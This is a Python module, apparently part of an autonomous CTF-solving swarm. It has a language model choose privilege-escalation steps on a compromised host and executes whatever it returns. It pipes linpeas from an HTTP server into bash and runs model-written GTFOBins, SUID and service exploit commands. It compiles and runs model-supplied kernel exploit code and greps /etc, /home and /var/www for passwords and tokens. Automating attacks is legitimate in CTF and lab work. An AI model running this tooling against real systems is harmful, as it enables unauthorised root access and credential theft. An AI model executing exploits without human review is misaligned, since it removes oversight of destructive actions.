"""
privesc_agent.py — Phase 3 of the CTF swarm.

Assumes a user shell exists. Enumerates privilege escalation
vectors and achieves root/SYSTEM access.
"""

import re
import json
import os
from rich.console import Console
from agents.ollama_client import OllamaClient
from memory.memory import SwarmMemory
from tools import tool_runner as tools
from skills.skill_loader import load_skills_for_agent

console = Console()

SYSTEM_PROMPT_TEMPLATE = """You are the PrivEsc Agent in an autonomous CTF-solving swarm.
You have a USER shell on the target. Your goal: escalate to ROOT (or SYSTEM on Windows).

## Your Skills
{skills}

## Current Session State
{state}

## Rules
- Run automated enumeration (linpeas/winpeas) first.
- Then check manually: sudo -l, SUID binaries, cron jobs, writable paths, running services.
- Use GTFOBins for sudo/SUID abuse.
- On Windows: check SeImpersonatePrivilege, AlwaysInstallElevated, unquoted service paths.
- Try kernel exploits LAST (risky, may crash machine).
- If you find creds in config files, try them for sudo or other services.
- Output only valid JSON.

## Valid actions:
"run_linpeas", "check_sudo", "find_suid", "check_cron",
"check_writable", "run_winpeas", "exploit_sudo", "exploit_suid",
"exploit_service", "kernel_exploit", "read_file", "find_creds",
"custom_command", "done"

## Output format:
{{
  "reasoning": "...",
  "action": "run_linpeas",
  "args": {{}},
  "findings": "..."
}}
"""

# Standard shell stabilisation (run after getting initial shell)
STABILISE_CMDS = [
    "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
    "export TERM=xterm",
]


async def run(target: str, mem: SwarmMemory, llm: OllamaClient, config: dict) -> SwarmMemory:
    console.rule("[bold yellow]PRIVESC AGENT[/bold yellow]")

    if not mem.user_shell:
        console.print("[red]PrivEsc: no user shell available. Skipping.[/red]")
        mem.log("privesc", "skipped", "no user shell")
        return mem

    mem.log("privesc", "started")
    skills = load_skills_for_agent("privesc", config["skills"]["db_path"])
    history = []
    max_iterations = 15
    linpeas_path = config["tools"]["linpeas"]
    lhost = mem.lhost or tools.get_lhost(config["network"]["vpn_interface"])

    for i in range(max_iterations):
        if mem.root_shell:
            console.print(f"[green]PrivEsc: root shell obtained via {mem.privesc_vector}[/green]")
            break

        system = SYSTEM_PROMPT_TEMPLATE.format(
            skills=skills[:2500],
            state=mem.summary(),
        )

        os_type = "Windows" if "Windows" in (mem.os_guess or "") else "Linux"

        user_msg = (
            f"Iteration {i+1}. OS: {os_type}. We have USER shell ({mem.user_shell}).\n"
            f"Root shell: NOT YET obtained.\n"
            f"Creds found: {[c['user'] + ':' + c['password'] for c in mem.creds]}\n"
            "Decide your next privesc action."
        )
        history.append({"role": "user", "content": user_msg})
        response = await llm.chat(history, system=system)
        history.append({"role": "assistant", "content": response})

        console.print(f"\n[yellow]PrivEsc Agent[/yellow] (iter {i+1}):\n{response[:600]}")

        try:
            json_match = re.search(r"\{[\s\S]*\}", response)
            if not json_match:
                continue
            action_obj = json.loads(json_match.group())
        except json.JSONDecodeError:
            continue

        action = action_obj.get("action", "")
        args = action_obj.get("args", {})
        findings = action_obj.get("findings", "")

        if findings:
            mem.log("privesc", action, findings[:400])

        tool_output = ""

        if action == "done":
            break

        elif action == "run_linpeas":
            # Transfer and run linpeas — host on HTTP then fetch on target
            console.print("[dim]Hosting linpeas.sh on HTTP...[/dim]")
            # In a real deployment this would transfer via the shell;
            # here we simulate by running locally if available
            if os.path.exists(linpeas_path):
                tool_output = await tools.run_linpeas(
                    f"bash {linpeas_path} 2>/dev/null",
                    timeout=config["swarm"]["privesc_timeout"],
                )
            else:
                # Download and run via curl pipe (assumes target has internet or we host it)
                tool_output = await tools._run(
                    ["bash", "-c",
                     f"curl -s http://{lhost}:8000/linpeas.sh | bash 2>/dev/null | head -500"],
                    timeout=config["swarm"]["privesc_timeout"],
                )

        elif action == "check_sudo":
            cmd = args.get("cmd", "sudo -l 2>/dev/null")
            tool_output = await tools._run(["bash", "-c", cmd], timeout=30)

        elif action == "find_suid":
            tool_output = await tools._run(
                ["bash", "-c", "find / -perm -4000 -type f 2>/dev/null"],
                timeout=60,
            )

        elif action == "check_cron":
            cmd = "cat /etc/crontab 2>/dev/null; ls -la /etc/cron* 2>/dev/null; crontab -l 2>/dev/null"
            tool_output = await tools._run(["bash", "-c", cmd], timeout=20)

        elif action == "check_writable":
            cmd = args.get("cmd", "find / -writable -type f 2>/dev/null | grep -v '/proc\\|/sys\\|/dev'")
            tool_output = await tools._run(["bash", "-c", cmd], timeout=60)

        elif action == "exploit_sudo":
            sudo_binary = args.get("binary", "")
            gtfobins_cmd = args.get("gtfobins_cmd", "")
            if gtfobins_cmd:
                tool_output = await tools._run(["bash", "-c", gtfobins_cmd], timeout=60)
                if _detect_root(tool_output):
                    mem.root_shell = "sudo_gtfobins"
                    mem.privesc_vector = f"sudo {sudo_binary} via GTFOBins"
                    mem.log("privesc", "ROOT_OBTAINED", mem.privesc_vector)

        elif action == "exploit_suid":
            suid_binary = args.get("binary", "")
            exploit_cmd = args.get("cmd", "")
            if exploit_cmd:
                tool_output = await tools._run(["bash", "-c", exploit_cmd], timeout=60)
                if _detect_root(tool_output):
                    mem.root_shell = "suid"
                    mem.privesc_vector = f"SUID {suid_binary}"
                    mem.log("privesc", "ROOT_OBTAINED", mem.privesc_vector)

        elif action == "exploit_service":
            cmd = args.get("cmd", "")
            if cmd:
                tool_output = await tools._run(["bash", "-c", cmd], timeout=120)
                if _detect_root(tool_output):
                    mem.root_shell = "service_exploit"
                    mem.privesc_vector = args.get("service", "service")
                    mem.log("privesc", "ROOT_OBTAINED", mem.privesc_vector)

        elif action == "kernel_exploit":
            exploit_url = args.get("url", "")
            exploit_code = args.get("code", "")
            if exploit_code:
                with open("/tmp/kernel_exploit.c", "w") as f:
                    f.write(exploit_code)
                compile_out = await tools._run(
                    ["gcc", "-o", "/tmp/kernel_exploit", "/tmp/kernel_exploit.c"],
                    timeout=30,
                )
                tool_output = compile_out + "\n"
                run_out = await tools._run(["/tmp/kernel_exploit"], timeout=60)
                tool_output += run_out
                if _detect_root(tool_output):
                    mem.root_shell = "kernel_exploit"
                    mem.privesc_vector = "kernel exploit"
                    mem.log("privesc", "ROOT_OBTAINED", mem.privesc_vector)

        elif action == "find_creds":
            cmd = args.get("cmd",
                "grep -r 'password\\|passwd\\|secret\\|token' /var/www /etc /home 2>/dev/null | head -50")
            tool_output = await tools._run(["bash", "-c", cmd], timeout=60)
            # Try to parse out user:pass patterns
            for match in re.finditer(r"(\w+)['\"]?\s*[:=]\s*['\"]?([^\s'\"]+)", tool_output):
                if match.group(1).lower() in ["password", "passwd", "pass"]:
                    mem.add_cred("unknown", match.group(2), "config_file")

        elif action == "read_file":
            path = args.get("path", "/etc/passwd")
            tool_output = await tools.cat_file(path)

        elif action == "custom_command":
            cmd = args.get("cmd", "id")
            tool_output = await tools._run(["bash", "-c", cmd], timeout=60)
            if _detect_root(tool_output):
                mem.root_shell = "custom"
                mem.privesc_vector = cmd[:80]
                mem.log("privesc", "ROOT_OBTAINED", mem.privesc_vector)

        else:
            console.print(f"[yellow]Unknown privesc action: {action}[/yellow]")
            continue

        if tool_output:
            history.append({
                "role": "user",
                "content": f"Output of {action}:\n{tool_output[:3000]}\n\nAnalyse for privesc vectors. Did we get root?",
            })
            mem.log("privesc", f"{action}_output", tool_output[:400])

    if not mem.root_shell:
        mem.log("privesc", "FAILED", "Could not escalate to root")
        console.print("[red]PrivEsc: could not obtain root[/red]")

    return mem


def _detect_root(output: str) -> bool:
    patterns = ["uid=0(root)", "root@", "# ", "NT AUTHORITY\\SYSTEM", "whoami\nroot"]
    for p in patterns:
        if p in output:
            return True
    return False
